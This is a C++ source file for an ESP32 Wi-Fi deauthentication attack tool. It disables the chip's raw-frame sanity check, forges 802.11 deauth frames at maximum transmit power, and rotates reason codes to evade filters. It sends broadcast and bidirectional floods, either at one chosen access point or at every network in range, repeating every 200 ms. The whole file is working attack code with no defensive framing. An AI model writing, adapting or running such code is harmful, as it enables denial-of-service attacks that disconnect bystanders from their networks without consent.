#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "deauther.h"

// ── Bypass ESP32 raw frame sanity check ──────────────────────
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
    (void)arg; (void)arg2; (void)arg3;
    return 0;
}

esp_err_t esp_wifi_80211_tx(wifi_interface_t ifx, const void *buffer, int len, bool en_sys_seq);

// ── Module globals ───────────────────────────────────────────
static Deauther* g_self = nullptr;
static const uint8_t g_bcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
static unsigned long g_last_bcast = 0;

// Reason‑code rotation pool — different reasons slip past filters
static const uint16_t g_reasons[] = {1,3,4,5,6,7,8,9,10,12,17,23,24};
static const int g_reason_cnt = sizeof(g_reasons)/sizeof(g_reasons[0]);

// ═══════════════════════════════════════════════════════════════
//  Max‑Power initialisation
// ═══════════════════════════════════════════════════════════════
void Deauther::maxPowerOn() {
    // CPU to 240 MHz
    setCpuFrequencyMhz(240);

    // Disable modem sleep so WiFi radio never idles
    esp_wifi_set_ps(WIFI_PS_NONE);

    // Max TX power (78 = 20 dBm on ESP32)
    esp_wifi_set_max_tx_power(78);


}

void Deauther::maxPowerOff() {
    setCpuFrequencyMhz(160);
    esp_wifi_set_ps(WIFI_PS_MIN_MODEM);
    esp_wifi_set_max_tx_power(52);
}

// ═══════════════════════════════════════════════════════════════
//  Frame helpers
// ═══════════════════════════════════════════════════════════════
static void build_frame(deauth_frame_adv_t* f, const uint8_t* ap,
                         const uint8_t* station, uint16_t reason,
                         uint16_t seq) {
    memset(f, 0, sizeof(*f));
    f->frame_control[0] = 0xC0;               // deauth mgmt frame
    f->frame_control[1] = 0x00;
    memcpy(f->station, station, 6);
    memcpy(f->sender, ap, 6);
    memcpy(f->access_point, ap, 6);
    f->fragment_sequence[0] = (seq << 4) & 0xF0;  // frag=0, seq lo nibble
    f->fragment_sequence[1] = (seq >> 4) & 0xFF;  // seq hi byte
    f->reason = reason;
}

// Fire a single frame with zero delay
void Deauther::fireDeauth(const uint8_t* ap, const uint8_t* station,
                           uint16_t reason, uint16_t seq,
                           wifi_interface_t iface) {
    deauth_frame_adv_t f;
    build_frame(&f, ap, station, reason, seq);
    esp_wifi_80211_tx(iface, &f, sizeof(f), false);
}

void Deauther::fireBoth(const uint8_t* ap, const uint8_t* station,
                         uint16_t reason, uint16_t seq) {
    fireDeauth(ap, station, reason, seq, WIFI_IF_AP);
    fireDeauth(ap, station, reason, seq, WIFI_IF_STA);
}

void Deauther::burstBoth(const uint8_t* ap, const uint8_t* station,
                          uint16_t reason, int count,
                          uint16_t* seq_io) {
    for (int i = 0; i < count; i++) {
        uint16_t s = (*seq_io)++;
        // Rotate reason codes every 4 frames
        uint16_t r = (i < 4) ? reason : g_reasons[(*seq_io) % g_reason_cnt];
        fireBoth(ap, station, r, s);
    }
}

// Broadcast deauth – kicks ALL clients from an AP
void Deauther::broadcastDeauth(const uint8_t* ap, uint16_t reason) {
    for (int i = 0; i < 8; i++) {
        uint16_t s = _seq_num++;
        fireBoth(ap, g_bcast, (i < 3) ? reason : g_reasons[s % g_reason_cnt], s);
    }
}

// Bidirectional: deauth AP→client AND client→AP (some drivers ignore one)
void Deauther::biDeauth(const uint8_t* ap, const uint8_t* station,
                         uint16_t reason) {
    burstBoth(ap, station, reason, 8, &_seq_num);           // AP → station
    burstBoth(station, ap, reason, 8, &_seq_num);           // station → AP
}

// ═══════════════════════════════════════════════════════════════
//  Constructor / Destructor
// ═══════════════════════════════════════════════════════════════
Deauther::Deauther() : _attacking(false), _attack_type(0), _eliminated(0), _seq_num(1) {
    g_self = this;
    memset(&_frame, 0, sizeof(_frame));
    _frame.frame_control[0] = 0xC0;
    _frame.frame_control[1] = 0x00;
    _frame.fragment_sequence[0] = 0xF0;
    _frame.fragment_sequence[1] = 0xFF;
    maxPowerOn();
}

Deauther::~Deauther() {
    stopAttack();
    maxPowerOff();
    if (g_self == this) g_self = nullptr;
}

// ═══════════════════════════════════════════════════════════════
//  startSingleAttack
// ═══════════════════════════════════════════════════════════════
bool Deauther::startSingleAttack(int network_idx, uint16_t reason) {
    Logger& log = Logger::instance();
    log.info(">>> SINGLE ATTACK net=%d reason=%d", network_idx, reason);

    stopAttack();
    _eliminated = 0;
    _attack_type = ATTACK_SINGLE;
    _seq_num = 1;

    uint8_t* bssid_ptr = WiFi.BSSID(network_idx);
    if (!bssid_ptr) { log.error("No BSSID"); return false; }

    uint8_t bssid[6]; memcpy(bssid, bssid_ptr, 6);
    memcpy(_frame.access_point, bssid, 6);
    memcpy(_frame.sender, bssid, 6);
    _frame.reason = reason;

    int ch = WiFi.channel(network_idx);
    WiFi.softAP(AP_SSID, AP_PASS, ch);

    // Enable promiscuous
    wifi_promiscuous_filter_t filt = {0};
    filt.filter_mask = WIFI_PROMIS_FILTER_MASK_ALL;
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_filter(&filt);
    esp_wifi_set_promiscuous_rx_cb(promiscuousCallback);

    // Phase 1: broadcast deauth (kick everyone now)
    broadcastDeauth(bssid, reason);

    // Phase 2: send deauth to every known BSSID variant
    fireBoth(bssid, g_bcast, 1, _seq_num++);
    fireBoth(bssid, g_bcast, 4, _seq_num++);
    fireBoth(bssid, g_bcast, 7, _seq_num++);

    _attacking = true;
    g_last_bcast = millis();
    log.info("Single attack ACTIVE on ch %d", ch);
    return true;
}

// ═══════════════════════════════════════════════════════════════
//  startAllAttack
// ═══════════════════════════════════════════════════════════════
bool Deauther::startAllAttack(uint16_t reason) {
    Logger& log = Logger::instance();
    log.info(">>> ALL-NETWORKS ATTACK reason=%d", reason);

    stopAttack();
    _eliminated = 0;
    _attack_type = ATTACK_ALL;
    _seq_num = 1;
    _frame.reason = reason;

    WiFi.softAPdisconnect();
    WiFi.mode(WIFI_MODE_STA);

    wifi_promiscuous_filter_t filt = {0};
    filt.filter_mask = WIFI_PROMIS_FILTER_MASK_ALL;
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_filter(&filt);
    esp_wifi_set_promiscuous_rx_cb(promiscuousCallback);

    _attacking = true;
    g_last_bcast = millis();
    log.info("All-networks attack ACTIVE");
    return true;
}

// ═══════════════════════════════════════════════════════════════
//  stopAttack
// ═══════════════════════════════════════════════════════════════
bool Deauther::stopAttack() {
    if (!_attacking) return true;
    Logger::instance().info("Stopping attack — eliminated %d", _eliminated);
    esp_wifi_set_promiscuous(false);
    _attacking = false;
    return true;
}

// ═══════════════════════════════════════════════════════════════
//  IRAM promiscuous callback  (runs in WiFi IRQ context)
// ═══════════════════════════════════════════════════════════════
void IRAM_ATTR Deauther::promiscuousCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (!g_self || !g_self->_attacking) return;
    (void)type;

    const wifi_promiscuous_pkt_t* pkt = (const wifi_promiscuous_pkt_t*)buf;
    const wifi_pkt_t* p = (const wifi_pkt_t*)pkt->payload;
    const mac_hdr_t* h = &p->hdr;

    int16_t plen = pkt->rx_ctrl.sig_len - (int)sizeof(mac_hdr_t);
    if (plen < 0) return;

    // Only react to packets FROM clients TO an AP
    if (memcmp(h->dest, h->bssid, 6) != 0) return;
    if (memcmp(h->dest, g_bcast, 6) == 0) return;
    if (memcmp(h->src, h->bssid, 6) == 0) return;   // skip AP→client

    if (g_self->_attack_type == ATTACK_SINGLE) {
        // Is this packet going to OUR target AP?
        if (memcmp(h->dest, g_self->_frame.sender, 6) != 0) return;
    }

    // ── Fire bidirectional deauth ──
    uint16_t s = g_self->_seq_num++;
    for (int i = 0; i < 4; i++) {
        uint16_t r = g_reasons[(s + i) % g_reason_cnt];
        Deauther::fireBoth(h->dest, h->src, r, s + i);
        Deauther::fireBoth(h->src, h->dest, r, s + i + 100);
    }
    g_self->_eliminated++;
}

// ═══════════════════════════════════════════════════════════════
//  loopTask  – called from main loop
// ═══════════════════════════════════════════════════════════════
void Deauther::loopTask() {
    if (!_attacking) return;

    // Broadcast deauth burst every 200ms for relentless pressure
    if (millis() - g_last_bcast > 200) {
        g_last_bcast = millis();
        if (_attack_type == ATTACK_SINGLE) {
            broadcastDeauth(_frame.sender, _frame.reason);
            // Also send deauth with varied reasons
            for (int i = 0; i < 4; i++) {
                uint16_t r = g_reasons[_seq_num % g_reason_cnt];
                fireBoth(_frame.sender, g_bcast, r, _seq_num++);
            }
        } else {
            // In ALL mode, just broadcast on current channel
            uint8_t dummy_ap[6] = {0};
            for (int i = 0; i < 3; i++) {
                fireBoth(dummy_ap, g_bcast, g_reasons[_seq_num % g_reason_cnt], _seq_num++);
            }
        }
    }
}
